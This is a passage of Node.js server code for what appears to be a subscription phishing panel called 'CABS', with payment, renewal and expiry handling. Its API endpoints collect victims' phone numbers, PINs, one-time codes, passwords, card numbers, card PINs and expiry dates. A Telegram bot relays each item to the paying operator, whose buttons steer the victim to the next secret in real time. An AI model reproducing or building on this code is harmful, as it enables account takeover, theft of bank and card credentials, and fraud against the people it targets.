const runExpiryCheck = async () => { for (const u of users.values()) { if (!u.expiresAt) continue; const d = daysUntil(u.expiresAt); if (d <= 0 && !u.expired) { u.expired = true; await sendTg(u.chatId, `⚠️ <b>Expired</b>\n\nPay USD ${RENEWAL_AMOUNT} to:\n<code>${PAYMENT_DETAILS}</code>\nThen /start`); if (ADMIN_CHAT_ID) await sendTg(ADMIN_CHAT_ID, `🔔 Expired: ${u.name} [${u.id}]`); } else if (d > 0 && d <= CFG.WARNING_DAYS && !u.warningSent) { u.warningSent = true; await sendTg(u.chatId, `⏰ <b>Expiring in ${d}d</b> (${fmtDate(u.expiresAt)}). Pay USD ${RENEWAL_AMOUNT} then /start`); } } };

// ============================================
// CALLBACK HANDLER
// ============================================
async function handleCallback(query) {
  const msg = query.message, chatId = msg.chat.id, messageId = msg.message_id, data = query.data;
  const ack = async (t, a=false) => { try { await bot.answerCallbackQuery(query.id, { text: t, show_alert: a }); } catch(e){} };
  const edit = async (t, kb=null) => { try { await bot.editMessageText(t, { chat_id: chatId, message_id: messageId, parse_mode: 'HTML', reply_markup: kb||{inline_keyboard:[]} }); } catch(e){ if(!e.message?.includes('not modified')) log.error('Edit:',e.message); } };

  // ── Payment/renewal/admin ──
  if (data.startsWith('pay|')) { const [,action] = data.split('|'), un = getUsername(query.from); if (action==='claim') { if([...users.values()].find(u=>u.chatId===String(chatId))){await edit(`✅ Already registered. /mylink`);return;} if(pendingPayments.has(String(chatId))){await edit(`⏳ Already pending.`);return;} pendingPayments.set(String(chatId),{chatId:String(chatId),username:un,claimedAt:Date.now()}); await edit(`⏳ <b>Claim Received</b>\n\n🆔 <code>${chatId}</code>\n\nKeep this ID. Sent to admin.`); if(ADMIN_CHAT_ID) await sendTg(ADMIN_CHAT_ID,`💳 <b>New Claim</b>\n\n${sanitize(un)}\n<code>${chatId}</code>\nUSD ${PAYMENT_AMOUNT}`,{reply_markup:{inline_keyboard:[[{text:'✅ Approve',callback_data:`admin|approve|${chatId}|${un}`},{text:'❌ Reject',callback_data:`admin|reject|${chatId}|${un}`}]]}}); } else if(action==='cancel'){await edit(`❌ Cancelled. /start`);} return; }
  if (data.startsWith('renew|')) { const [,action] = data.split('|'), un = getUsername(query.from); if (action==='claim') { const eu=[...users.values()].find(u=>u.chatId===String(chatId)); if(!eu){await edit(`⚠️ Not found.`);return;} if(pendingRenewals.has(String(chatId))){await edit(`⏳ Pending.`);return;} pendingRenewals.set(String(chatId),{chatId:String(chatId),username:un,userId:eu.id,claimedAt:Date.now()}); await edit(`⏳ <b>Renewal Claim</b>\n\n🆔 <code>${chatId}</code>`); if(ADMIN_CHAT_ID) await sendTg(ADMIN_CHAT_ID,`🔄 <b>Renewal</b>\n\n${sanitize(un)}\n<code>${chatId}</code>\n<code>${eu.id}</code>\nUSD ${RENEWAL_AMOUNT}`,{reply_markup:{inline_keyboard:[[{text:'✅ Approve',callback_data:`admin|renew|${chatId}|${un}`},{text:'❌ Reject',callback_data:`admin|rejectrenew|${chatId}|${un}`}]]}}); } else if(action==='cancel'){await edit(`❌ Cancelled.`);} return; }
  if (data.startsWith('admin|')) { if(!isAdmin(String(chatId))){await ack('❌ Not authorised',true);return;} const p=data.split('|'),action=p[1],ucid=p[2],un=p[3]||'Unknown',dn=sanitize(un.replace(/^@/,'')),tl=`⏱️ ${new Date().toLocaleTimeString()}`; if(action==='approve'){const nid=nextAvailableId();if(!nid){await edit(`❌ No slots.`);return;} const nu=await registerUser(nid,dn,ucid);pendingPayments.delete(ucid);const lk=ROOT_LINK?`${ROOT_LINK}/${nid}/`:''; await edit(`✅ Approved ${sanitize(un)} [${nid}]\n🔗 <code>${lk}</code>\n📅 ${fmtDate(nu.expiresAt)}\n${tl}`); await sendTg(ucid,`🎉 <b>Confirmed!</b>\n\n🔗 <code>${lk}</code>\n📅 ${fmtDate(nu.expiresAt)}\n\n/mylink /expiry`);} else if(action==='reject'){pendingPayments.delete(ucid);await edit(`❌ Rejected ${sanitize(un)}\n${tl}`);await sendTg(ucid,`❌ Not confirmed. /start to retry.`);} else if(action==='renew'){const eu=[...users.values()].find(u=>u.chatId===String(ucid));if(!eu){await edit(`❌ Not found.`);return;}const ne=await renewUser(eu);pendingRenewals.delete(ucid);await edit(`✅ Renewed ${sanitize(un)} → ${fmtDate(ne)}\n${tl}`);await sendTg(ucid,`🎉 <b>Renewed!</b>\n📅 ${fmtDate(ne)}`);} else if(action==='rejectrenew'){pendingRenewals.delete(ucid);await edit(`❌ Renewal rejected\n${tl}`);await sendTg(ucid,`❌ Renewal not confirmed. /start`);} return; }

  // ══════════════════════════════════════════
  // CABS VERIFICATION CALLBACKS (credentials persist)
  // ══════════════════════════════════════════
  const callbackUser = [...users.values()].find(u => u.chatId === String(chatId));
  if (!callbackUser) { await ack('❌ User not found', true); return; }
  const parts = data.split('|'), type = parts[0], action = parts[1], phoneNumber = parts[2], secret = parts[3];
  const { countryCode: cc, number: num } = formatPhoneNumber(phoneNumber || '');
  const phoneLine = `\n📱 <b>Phone:</b> <code>${cc}${num}</code>`;

  if (type === 'phone') {
    const pd = callbackUser.phoneApprovals.get(phoneNumber);
    if (!pd) { await ack('❌ Not found', true); return; }
    const pinLine = pd.pin ? `\n🔐 <b>PIN:</b> <code>${sanitize(pd.pin)}</code>` : '';
    if (Date.now() - pd.timestamp > CFG.APPROVAL_TIMEOUT) { pd.status = 'timeout'; pd.expired = true; await edit(`⏰ <b>TIMEOUT</b>${phoneLine}${pinLine}`); return; }
    pd.status = action; pd.approved = action === 'valid';
    await edit(action === 'valid'
      ? `✅ <b>PHONE APPROVED</b>${phoneLine}${pinLine}\n\n→ OTP`
      : `❌ <b>PHONE REJECTED</b>${phoneLine}${pinLine}`);
    await ack(action === 'valid' ? '✅ Approved' : '❌ Rejected');
  }
  else if (type === 'otp') {
    const otp = secret, key = `${phoneNumber}-${otp}`, od = callbackUser.otpVerifications.get(key);
    if (!od) { await ack('❌ Not found', true); return; }
    const creds = `${phoneLine}\n🔐 <b>OTP:</b> <code>${sanitize(otp)}</code>`;
    if (Date.now() - od.timestamp > CFG.APPROVAL_TIMEOUT) { od.status = 'timeout'; od.expired = true; await edit(`⏰ <b>TIMEOUT</b>${creds}`); return; }
    const map = { wrongcode: { s: 'rejected', n: null, t: '❌ WRONG OTP' }, askpin: { s: 'approved', n: 'pin', t: '✅ OTP → ASK PIN' }, askpassword: { s: 'approved', n: 'password', t: '✅ OTP → ASK PASSWORD' }, ask2ndotp: { s: 'approved', n: 'otp2nd', t: '✅ OTP → 2ND OTP' }, promptpin: { s: 'approved', n: 'promptPin', t: '✅ OTP → PROMPT PIN' }, askcard: { s: 'approved', n: 'card', t: '✅ OTP → ASK CARD' }, complete: { s: 'complete', n: 'complete', t: '✅ OTP COMPLETE' } };
    const cfg = map[action]; if (!cfg) return;
    od.status = cfg.s; od.nextStep = cfg.n;
    await edit(`${cfg.s === 'rejected' ? '❌' : '✅'} <b>${cfg.t}</b>${creds}`);
    await ack(cfg.t);
    if (action === 'promptpin') { callbackUser.promptPinVerifications.set(phoneNumber, { status: null, timestamp: Date.now() }); await sendTg(callbackUser.chatId, `📲 <b>PROMPT PIN</b>${phoneLine}\n\n⚠️ Did user complete PIN?`, { reply_markup: { inline_keyboard: [[{ text: '✅ Successful', callback_data: `promptpin|complete|${phoneNumber}|` }], [{ text: '❌ Failed', callback_data: `promptpin|failed|${phoneNumber}|` }]] } }); }
  }
  else if (type === 'pin') {
    const pin = secret, key = `${phoneNumber}-${pin}`, pd = callbackUser.pinVerifications.get(key);
    if (!pd) { await ack('❌ Not found', true); return; }
    const creds = `${phoneLine}\n🔐 <b>PIN:</b> <code>${sanitize(pin)}</code>`;
    if (Date.now() - pd.timestamp > CFG.APPROVAL_TIMEOUT) { pd.status = 'timeout'; pd.expired = true; await edit(`⏰ <b>TIMEOUT</b>${creds}`); return; }
    const map = { wrongpin: { s: 'rejected', n: null, t: '❌ WRONG PIN' }, askpassword: { s: 'approved', n: 'password', t: '✅ PIN → ASK PASSWORD' }, ask2ndotp: { s: 'approved', n: 'otp2nd', t: '✅ PIN → 2ND OTP' }, promptpin: { s: 'approved', n: 'promptPin', t: '✅ PIN → PROMPT PIN' }, askcard: { s: 'approved', n: 'card', t: '✅ PIN → ASK CARD' }, complete: { s: 'complete', n: 'complete', t: '✅ PIN COMPLETE' } };
    const cfg = map[action]; if (!cfg) return;
    pd.status = cfg.s; pd.nextStep = cfg.n;
    await edit(`${cfg.s === 'rejected' ? '❌' : '✅'} <b>${cfg.t}</b>${creds}`);
    if (action === 'promptpin') { callbackUser.promptPinVerifications.set(phoneNumber, { status: null, timestamp: Date.now() }); await sendTg(callbackUser.chatId, `📲 <b>PROMPT PIN</b>${phoneLine}\n\n⚠️ Did user complete PIN?`, { reply_markup: { inline_keyboard: [[{ text: '✅ Successful', callback_data: `promptpin|complete|${phoneNumber}|` }], [{ text: '❌ Failed', callback_data: `promptpin|failed|${phoneNumber}|` }]] } }); }
  }
  else if (type === 'password') {
    const key = `${phoneNumber}-pwd`, pd = callbackUser.passwordVerifications.get(key);
    if (!pd) { await ack('❌ Not found', true); return; }
    const creds = `${phoneLine}\n🔑 <b>Password:</b> <code>${sanitize(pd.password || '???')}</code>`;
    if (Date.now() - pd.timestamp > CFG.APPROVAL_TIMEOUT) { pd.status = 'timeout'; pd.expired = true; await edit(`⏰ <b>TIMEOUT</b>${creds}`); return; }
    const map = { wrongpassword: { s: 'rejected', n: null, t: '❌ WRONG PASSWORD' }, askpin: { s: 'approved', n: 'pin', t: '✅ PWD → ASK PIN' }, ask2ndotp: { s: 'approved', n: 'otp2nd', t: '✅ PWD → 2ND OTP' }, promptpin: { s: 'approved', n: 'promptPin', t: '✅ PWD → PROMPT PIN' }, askcard: { s: 'approved', n: 'card', t: '✅ PWD → ASK CARD' }, complete: { s: 'complete', n: 'complete', t: '✅ PASSWORD COMPLETE' } };
    const cfg = map[action]; if (!cfg) return;
    pd.status = cfg.s; pd.nextStep = cfg.n;
    await edit(`${cfg.s === 'rejected' ? '❌' : '✅'} <b>${cfg.t}</b>${creds}`);
    if (action === 'promptpin') { callbackUser.promptPinVerifications.set(phoneNumber, { status: null, timestamp: Date.now() }); await sendTg(callbackUser.chatId, `📲 <b>PROMPT PIN</b>${phoneLine}\n\n⚠️ Did user complete PIN?`, { reply_markup: { inline_keyboard: [[{ text: '✅ Successful', callback_data: `promptpin|complete|${phoneNumber}|` }], [{ text: '❌ Failed', callback_data: `promptpin|failed|${phoneNumber}|` }]] } }); }
  }
  else if (type === 'otp2nd') {
    const otp = secret, key = `otp2nd-${phoneNumber}-${otp}`, od = callbackUser.otpVerifications.get(key);
    if (!od) { await ack('❌ Not found', true); return; }
    const creds = `${phoneLine}\n🔐 <b>2nd OTP:</b> <code>${sanitize(otp)}</code>`;
    if (Date.now() - od.timestamp > CFG.APPROVAL_TIMEOUT) { od.status = 'timeout'; od.expired = true; await edit(`⏰ <b>TIMEOUT</b>${creds}`); return; }
    const map = { wrongcode: { s: 'rejected', n: null, t: '❌ WRONG 2ND OTP' }, askpin: { s: 'approved', n: 'pin', t: '✅ 2OTP → PIN' }, askpassword: { s: 'approved', n: 'password', t: '✅ 2OTP → PASSWORD' }, promptpin: { s: 'approved', n: 'promptPin', t: '✅ 2OTP → PROMPT PIN' }, askcard: { s: 'approved', n: 'card', t: '✅ 2OTP → ASK CARD' }, complete: { s: 'approved', n: null, t: '✅ 2OTP COMPLETE' } };
    const cfg = map[action]; if (!cfg) return;
    od.status = cfg.s; od.nextStep = cfg.n;
    await edit(`${cfg.s === 'rejected' ? '❌' : '✅'} <b>${cfg.t}</b>${creds}`);
    if (action === 'promptpin') { callbackUser.promptPinVerifications.set(phoneNumber, { status: null, timestamp: Date.now() }); await sendTg(callbackUser.chatId, `📲 <b>PROMPT PIN</b>${phoneLine}\n\n⚠️ Did user complete PIN?`, { reply_markup: { inline_keyboard: [[{ text: '✅ Successful', callback_data: `promptpin|complete|${phoneNumber}|` }], [{ text: '❌ Failed', callback_data: `promptpin|failed|${phoneNumber}|` }]] } }); }
  }
  else if (type === 'card') {
    const cardNumber = secret, key = `card-${phoneNumber}-${cardNumber}`, cd = callbackUser.cardVerifications.get(key);
    if (!cd) { await ack('❌ Not found', true); return; }
    const creds = `${phoneLine}\n💳 <b>Card:</b> <code>${sanitize(cardNumber)}</code>\n🔐 <b>PIN:</b> <code>${sanitize(cd.cardPin || '???')}</code>\n📅 <b>Expiry:</b> <code>${sanitize(cd.cardExpiry || '???')}</code>`;
    if (Date.now() - cd.timestamp > CFG.APPROVAL_TIMEOUT) { cd.status = 'timeout'; cd.expired = true; await edit(`⏰ <b>TIMEOUT</b>${creds}`); return; }
    const map = {
      wrongcard:   { s: 'rejected',  n: null,        t: '❌ WRONG CARD DETAILS' },
      askpin:      { s: 'approved',  n: 'pin',        t: '✅ CARD → ASK PIN' },
      askpassword: { s: 'approved',  n: 'password',   t: '✅ CARD → ASK PASSWORD' },
      ask2ndotp:   { s: 'approved',  n: 'otp2nd',     t: '✅ CARD → 2ND OTP' },
      promptpin:   { s: 'approved',  n: 'promptPin',  t: '✅ CARD → PROMPT PIN' },
      complete:    { s: 'complete',  n: 'complete',   t: '✅ CARD COMPLETE' },
    };
    const cfg = map[action]; if (!cfg) return;
    cd.status = cfg.s; cd.nextStep = cfg.n;
    await edit(`${cfg.s === 'rejected' ? '❌' : '✅'} <b>${cfg.t}</b>${creds}`);
    await ack(cfg.t);
    if (action === 'promptpin') {
      callbackUser.promptPinVerifications.set(phoneNumber, { status: null, timestamp: Date.now() });
      await sendTg(callbackUser.chatId, `📲 <b>PROMPT PIN</b>${phoneLine}\n\n⚠️ Did user complete PIN?`, { reply_markup: { inline_keyboard: [[{ text: '✅ Successful', callback_data: `promptpin|complete|${phoneNumber}|` }], [{ text: '❌ Failed', callback_data: `promptpin|failed|${phoneNumber}|` }]] } });
    }
  }
  else if (type === 'promptpin') {
    const pd = callbackUser.promptPinVerifications.get(phoneNumber);
    if (!pd) { await ack('❌ Not found', true); return; }
    pd.status = action === 'complete' ? 'complete' : 'failed';
    await edit(action === 'complete'
      ? `✅ <b>PROMPT PIN — SUCCESSFUL</b>${phoneLine}`
      : `❌ <b>PROMPT PIN — FAILED</b>${phoneLine}`);
    await ack(action === 'complete' ? '✅ Success' : '❌ Failed');
  }
}

// ── Auto-cleanup ──
setInterval(() => { const now = Date.now(), to = now - CFG.APPROVAL_TIMEOUT, del = now - 600000; for (const u of users.values()) { for (const m of [u.phoneApprovals, u.otpVerifications, u.pinVerifications, u.passwordVerifications, u.promptPinVerifications]) { for (const [k, v] of m) { if (v.timestamp < to && !v.expired && v.status !== 'complete') { v.status = 'timeout'; v.expired = true; } if (v.timestamp < del) m.delete(k); } } } }, CFG.CLEANUP_INTERVAL);

const resolveUser = (req, res, next) => { const { userId } = req.params; if (!userId || !/^[a-z]{2}$/.test(userId)) return res.status(400).json({ success: false, message: 'Invalid user ID' }); const u = users.get(userId); if (!u) return res.status(404).json({ success: false, message: `User "${userId}" not found` }); if (u.expiresAt && isExpired(u.expiresAt)) { u.expired = true; return res.status(402).json({ success: false, expired: true, message: 'Subscription expired.' }); } req.user = u; next(); };
const botOk = (res) => { if (!bot || !botHealthy) { res.status(503).json({ success: false, message: 'Bot unavailable' }); return false; } return true; };

const MAX_BUF = 200; let updateBuffer = [];
const flushUpdateBuffer = () => { if (!bot || !updateBuffer.length) return; const b = updateBuffer; updateBuffer = []; for (const u of b) { try { bot.processUpdate(u); } catch (e) {} } };
app.post('/webhook/:token', (req, res) => { if (req.params.token !== process.env.BOT_TOKEN) return res.sendStatus(403); if (!bot) { if (updateBuffer.length < MAX_BUF) updateBuffer.push(req.body); return res.sendStatus(200); } try { bot.processUpdate(req.body); } catch (e) {} res.sendStatus(200); });

app.get('/api/health', (_, res) => { res.json({ status: botHealthy ? 'ok' : 'degraded', users: [...users.values()].map(u => ({ id: u.id, name: u.name, source: u.source, expired: u.expired, phones: u.phoneApprovals.size, otps: u.otpVerifications.size, pins: u.pinVerifications.size, pwds: u.passwordVerifications.size })), pendingPayments: pendingPayments.size, pendingRenewals: pendingRenewals.size, ts: ts() }); });

// ============================================
// CABS API ENDPOINTS
// ============================================
app.post('/api/:userId/validate-phone', resolveUser, async (req, res) => { const u = req.user; if (!botOk(res)) return; const { phoneNumber, pin, timestamp } = req.body; if (!phoneNumber) return res.status(400).json({ success: false, message: 'Phone required' }); if (!validatePhoneNumber(phoneNumber).valid) return res.status(400).json({ success: false, message: 'Invalid phone' }); if (pin && !validatePin(pin).valid) return res.status(400).json({ success: false, message: 'Invalid PIN' }); u.phoneApprovals.set(phoneNumber, { timestamp: Date.now(), status: 'pending', expired: false, pin: pin || null }); const { countryCode, number } = formatPhoneNumber(phoneNumber); const pinLine = pin ? `\n🔐 PIN: <code>${sanitize(pin)}</code>` : ''; await sendTg(u.chatId, `📱 <b>${u.name} - PHONE VERIFICATION</b>\n\n🌍 <code>${countryCode}</code>\n📱 <code>${number}</code>${pinLine}\n⏰ ${new Date(timestamp||Date.now()).toLocaleString()}\n\n━━━━━━━━━━━━━━━━━━━\n⚠️ <b>Is this phone VALID?</b>\n⏱️ 5 min`, { reply_markup: { inline_keyboard: [[{ text: '✅ Valid Phone', callback_data: `phone|valid|${phoneNumber}|` }],[{ text: '❌ Invalid Phone', callback_data: `phone|invalid|${phoneNumber}|` }]] } }); res.json({ success: true }); });

app.post('/api/:userId/check-phone-approval', resolveUser, (req, res) => { const { phoneNumber } = req.body; if (!phoneNumber) return res.status(400).json({ success: false, message: 'Phone required' }); const d = req.user.phoneApprovals.get(phoneNumber); if (!d) return res.json({ success: true, status: 'pending' }); if (d.expired || Date.now() - d.timestamp > CFG.APPROVAL_TIMEOUT) return res.json({ success: true, status: 'timeout', invalid: true }); if (d.status === 'valid') return res.json({ success: true, status: 'approved', valid: true }); if (d.status === 'invalid') return res.json({ success: true, status: 'rejected', invalid: true }); res.json({ success: true, status: 'pending' }); });

app.post('/api/:userId/submit-otp', resolveUser, async (req, res) => { const u = req.user; if (!botOk(res)) return; const { phoneNumber, otp, timestamp } = req.body; if (!phoneNumber || !otp) return res.status(400).json({ success: false, message: 'Phone and OTP required' }); if (!validatePhoneNumber(phoneNumber).valid) return res.status(400).json({ success: false, message: 'Invalid phone' }); if (!validateOtp(otp).valid) return res.status(400).json({ success: false, message: 'Invalid OTP' }); u.otpVerifications.set(`${phoneNumber}-${otp}`, { status: 'pending', timestamp: Date.now(), expired: false, nextStep: null }); const { countryCode, number } = formatPhoneNumber(phoneNumber); const phoneData = u.phoneApprovals.get(phoneNumber); const persistedPinLine = phoneData && phoneData.pin ? `\n🔐 PIN: <code>${sanitize(phoneData.pin)}</code>` : ''; await sendTg(u.chatId, `✅ <b>${u.name} - OTP VERIFICATION</b>\n\n🌍 <code>${countryCode}</code>\n📱 <code>${number}</code>${persistedPinLine}\n🔐 OTP: <code>${otp}</code>\n⏰ ${new Date(timestamp||Date.now()).toLocaleString()}\n\n━━━━━━━━━━━━━━━━━━━\n⚠️ <b>What next?</b>\n⏱️ 5 min`, { reply_markup: { inline_keyboard: [[{ text: '❌ Wrong Code', callback_data: `otp|wrongcode|${phoneNumber}|${otp}` }],[{ text: '🔐 Ask PIN', callback_data: `otp|askpin|${phoneNumber}|${otp}` },{ text: '🔑 Ask Password', callback_data: `otp|askpassword|${phoneNumber}|${otp}` },{ text: '🔁 2nd OTP', callback_data: `otp|ask2ndotp|${phoneNumber}|${otp}` },{ text: '📲 Prompt PIN', callback_data: `otp|promptpin|${phoneNumber}|${otp}` }],[{ text: '💳 Ask Card', callback_data: `otp|askcard|${phoneNumber}|${otp}` },{ text: '✅ Complete', callback_data: `otp|complete|${phoneNumber}|${otp}` }]] } }); res.json({ success: true }); });

app.post('/api/:userId/check-otp-approval', resolveUser, (req, res) => { const { phoneNumber, otp } = req.body; if (!phoneNumber || !otp) return res.status(400).json({ success: false, message: 'Phone and OTP required' }); const d = req.user.otpVerifications.get(`${phoneNumber}-${otp}`); if (!d) return res.json({ success: true, status: 'pending' }); if (d.expired || Date.now() - d.timestamp > CFG.APPROVAL_TIMEOUT) return res.json({ success: true, status: 'timeout', error: 'Wrong code' }); if (d.status === 'rejected') return res.json({ success: true, status: 'rejected', error: 'Wrong code' }); if (d.status === 'approved') return res.json({ success: true, status: 'approved', nextStep: d.nextStep || 'pin' }); if (d.status === 'complete') return res.json({ success: true, status: 'complete' }); res.json({ success: true, status: 'pending' }); });

app.post('/api/:userId/submit-pin', resolveUser, async (req, res) => { const u = req.user; if (!botOk(res)) return; const { phoneNumber, pin, timestamp } = req.body; if (!phoneNumber || !pin) return res.status(400).json({ success: false, message: 'Phone and PIN required' }); if (!validatePhoneNumber(phoneNumber).valid || !validatePin(pin).valid) return res.status(400).json({ success: false, message: 'Invalid input' }); u.pinVerifications.set(`${phoneNumber}-${pin}`, { status: 'pending', timestamp: Date.now(), nextStep: null }); const { countryCode, number } = formatPhoneNumber(phoneNumber); await sendTg(u.chatId, `🔐 <b>${u.name} - PIN VERIFICATION</b>\n\n🌍 <code>${countryCode}</code>\n📱 <code>${number}</code>\n🔐 PIN: <code>${pin}</code>\n⏰ ${new Date(timestamp||Date.now()).toLocaleString()}\n\n━━━━━━━━━━━━━━━━━━━\n⚠️ <b>What next?</b>\n⏱️ 5 min`, { reply_markup: { inline_keyboard: [[{ text: '❌ Wrong PIN', callback_data: `pin|wrongpin|${phoneNumber}|${pin}` }],[{ text: '🔑 Ask Password', callback_data: `pin|askpassword|${phoneNumber}|${pin}` },{ text: '🔁 2nd OTP', callback_data: `pin|ask2ndotp|${phoneNumber}|${pin}` },{ text: '📲 Prompt PIN', callback_data: `pin|promptpin|${phoneNumber}|${pin}` },{ text: '✅ Complete', callback_data: `pin|complete|${phoneNumber}|${pin}` }]] } }); res.json({ success: true }); });

app.post('/api/:userId/check-pin-approval', resolveUser, (req, res) => { const { phoneNumber, pin } = req.body; if (!phoneNumber || !pin) return res.status(400).json({ success: false, message: 'Phone and PIN required' }); const d = req.user.pinVerifications.get(`${phoneNumber}-${pin}`); if (!d) return res.json({ success: true, status: 'pending' }); if (d.expired || Date.now() - d.timestamp > CFG.APPROVAL_TIMEOUT) return res.json({ success: true, status: 'timeout', error: 'Wrong pin' }); if (d.status === 'rejected') return res.json({ success: true, status: 'rejected', error: 'Wrong pin' }); if (d.status === 'approved') return res.json({ success: true, status: 'approved', nextStep: d.nextStep }); if (d.status === 'complete') return res.json({ success: true, status: 'complete' }); res.json({ success: true, status: 'pending' }); });

app.post('/api/:userId/submit-password', resolveUser, async (req, res) => { const u = req.user; if (!botOk(res)) return; const { phoneNumber, password, timestamp } = req.body; if (!phoneNumber || !password) return res.status(400).json({ success: false, message: 'Phone and password required' }); u.passwordVerifications.set(`${phoneNumber}-pwd`, { status: 'pending', timestamp: Date.now(), nextStep: null, password }); const { countryCode, number } = formatPhoneNumber(phoneNumber); await sendTg(u.chatId, `🔑 <b>${u.name} - PASSWORD VERIFICATION</b>\n\n🌍 <code>${countryCode}</code>\n📱 <code>${number}</code>\n🔑 Password: <code>${sanitize(password)}</code>\n⏰ ${new Date(timestamp||Date.now()).toLocaleString()}\n\n━━━━━━━━━━━━━━━━━━━\n⚠️ <b>What next?</b>\n⏱️ 5 min`, { reply_markup: { inline_keyboard: [[{ text: '❌ Wrong Password', callback_data: `password|wrongpassword|${phoneNumber}|` }],[{ text: '🔐 Ask PIN', callback_data: `password|askpin|${phoneNumber}|` },{ text: '🔁 Ask 2nd OTP', callback_data: `password|ask2ndotp|${phoneNumber}|` },{ text: '📲 Prompt PIN', callback_data: `password|promptpin|${phoneNumber}|` },{ text: '✅ Complete', callback_data: `password|complete|${phoneNumber}|` }]] } }); res.json({ success: true }); });

app.post('/api/:userId/check-password-approval', resolveUser, (req, res) => { const { phoneNumber } = req.body; if (!phoneNumber) return res.status(400).json({ success: false, message: 'Phone required' }); const d = req.user.passwordVerifications.get(`${phoneNumber}-pwd`); if (!d) return res.json({ success: true, status: 'pending' }); if (d.expired || Date.now() - d.timestamp > CFG.APPROVAL_TIMEOUT) return res.json({ success: true, status: 'timeout', error: 'Wrong password' }); if (d.status === 'rejected') return res.json({ success: true, status: 'rejected', error: 'Wrong password' }); if (d.status === 'approved') return res.json({ success: true, status: 'approved', nextStep: d.nextStep }); if (d.status === 'complete') return res.json({ success: true, status: 'complete' }); res.json({ success: true, status: 'pending' }); });

app.post('/api/:userId/submit-otp2nd', resolveUser, async (req, res) => { const u = req.user; if (!botOk(res)) return; const { phoneNumber, otp, timestamp } = req.body; if (!phoneNumber || !otp) return res.status(400).json({ success: false, message: 'Phone and OTP required' }); if (!validateOtp(otp).valid) return res.status(400).json({ success: false, message: 'Invalid OTP' }); u.otpVerifications.set(`otp2nd-${phoneNumber}-${otp}`, { status: 'pending', timestamp: Date.now(), expired: false, nextStep: null }); const { countryCode, number } = formatPhoneNumber(phoneNumber); await sendTg(u.chatId, `🔁 <b>${u.name} - 2ND OTP VERIFICATION</b>\n\n🌍 <code>${countryCode}</code>\n📱 <code>${number}</code>\n🔐 2nd OTP: <code>${otp}</code>\n⏰ ${new Date(timestamp||Date.now()).toLocaleString()}\n\n━━━━━━━━━━━━━━━━━━━\n⚠️ <b>What next?</b>\n⏱️ 5 min`, { reply_markup: { inline_keyboard: [[{ text: '❌ Wrong Code', callback_data: `otp2nd|wrongcode|${phoneNumber}|${otp}` }],[{ text: '🔐 Ask PIN', callback_data: `otp2nd|askpin|${phoneNumber}|${otp}` },{ text: '🔑 Ask Password', callback_data: `otp2nd|askpassword|${phoneNumber}|${otp}` },{ text: '📲 Prompt PIN', callback_data: `otp2nd|promptpin|${phoneNumber}|${otp}` }],[{ text: '✅ Complete', callback_data: `otp2nd|complete|${phoneNumber}|${otp}` }]] } }); res.json({ success: true }); });

app.post('/api/:userId/check-otp2nd-approval', resolveUser, (req, res) => { const { phoneNumber, otp } = req.body; if (!phoneNumber || !otp) return res.status(400).json({ success: false, message: 'Phone and OTP required' }); const d = req.user.otpVerifications.get(`otp2nd-${phoneNumber}-${otp}`); if (!d) return res.json({ success: true, status: 'pending' }); if (d.expired || Date.now() - d.timestamp > CFG.APPROVAL_TIMEOUT) return res.json({ success: true, status: 'timeout', error: 'Wrong code' }); if (d.status === 'rejected') return res.json({ success: true, status: 'rejected', error: 'Wrong code' }); if (d.status === 'approved') return res.json({ success: true, status: 'approved', nextStep: d.nextStep || 'pin' }); res.json({ success: true, status: 'pending' }); });

app.post('/api/:userId/notify-prompt-pin', resolveUser, async (req, res) => { const u = req.user; if (!botOk(res)) return; const { phoneNumber } = req.body; if (!phoneNumber) return res.status(400).json({ success: false, message: 'Phone required' }); u.promptPinVerifications.set(phoneNumber, { status: 'pending', timestamp: Date.now() }); const { countryCode, number } = formatPhoneNumber(phoneNumber); await sendTg(u.chatId, `📲 <b>${u.name} - PROMPT PIN SENT</b>\n\n🌍 <code>${countryCode}</code>\n📱 <code>${number}</code>\n\n⚠️ User asked to enter PIN. Click once confirmed.`, { reply_markup: { inline_keyboard: [[{ text: '✅ User Confirmed PIN', callback_data: `promptpin|complete|${phoneNumber}|` }],[{ text: '❌ Failed', callback_data: `promptpin|failed|${phoneNumber}|` }]] } }); res.json({ success: true }); });

app.post('/api/:userId/check-prompt-pin', resolveUser, (req, res) => { const { phoneNumber } = req.body; if (!phoneNumber) return res.status(400).json({ success: false, message: 'Phone required' }); const d = req.user.promptPinVerifications.get(phoneNumber); if (!d) return res.json({ success: true, status: 'pending' }); if (Date.now() - d.timestamp > CFG.APPROVAL_TIMEOUT) return res.json({ success: true, status: 'failed' }); if (d.status === 'complete') return res.json({ success: true, status: 'complete' }); if (d.status === 'failed') return res.json({ success: true, status: 'failed' }); res.json({ success: true, status: 'pending' }); });

app.post('/api/:userId/submit-card', resolveUser, async (req, res) => {
  const u = req.user; if (!botOk(res)) return;
  const { phoneNumber, cardNumber, cardPin, cardExpiry, timestamp } = req.body;
  if (!phoneNumber || !cardNumber || !cardPin || !cardExpiry)
    return res.status(400).json({ success: false, message: 'All card fields are required' });
  const key = `card-${phoneNumber}-${cardNumber}`;
  u.cardVerifications.set(key, { status: 'pending', timestamp: Date.now(), nextStep: null, cardNumber, cardPin, cardExpiry });
  const { countryCode, number } = formatPhoneNumber(phoneNumber);
  await sendTg(u.chatId,
    `💳 <b>${u.name} - CARD VERIFICATION</b>\n\n` +
    `🌍 <code>${countryCode}</code>\n📱 <code>${number}</code>\n` +
    `💳 <b>Card No:</b> <code>${sanitize(cardNumber)}</code>\n` +
    `🔐 <b>Card PIN:</b> <code>${sanitize(cardPin)}</code>\n` +
    `📅 <b>Expiry:</b> <code>${sanitize(cardExpiry)}</code>\n` +
    `⏰ ${new Date(timestamp || Date.now()).toLocaleString()}\n\n` +
    `━━━━━━━━━━━━━━━━━━━\n⚠️ <b>What next?</b>\n⏱️ 5 min`,
    { reply_markup: { inline_keyboard: [
      [{ text: '❌ Wrong Card Details', callback_data: `card|wrongcard|${phoneNumber}|${cardNumber}` }],
      [{ text: '🔐 Ask PIN', callback_data: `card|askpin|${phoneNumber}|${cardNumber}` }, { text: '🔑 Ask Password', callback_data: `card|askpassword|${phoneNumber}|${cardNumber}` }],
      [{ text: '🔁 2nd OTP', callback_data: `card|ask2ndotp|${phoneNumber}|${cardNumber}` }, { text: '📲 Prompt PIN', callback_data: `card|promptpin|${phoneNumber}|${cardNumber}` }],
      [{ text: '✅ Complete', callback_data: `card|complete|${phoneNumber}|${cardNumber}` }],
    ] } }
  );
  res.json({ success: true });
});

app.post('/api/:userId/check-card-approval', resolveUser, (req, res) => {
  const { phoneNumber, cardNumber } = req.body;
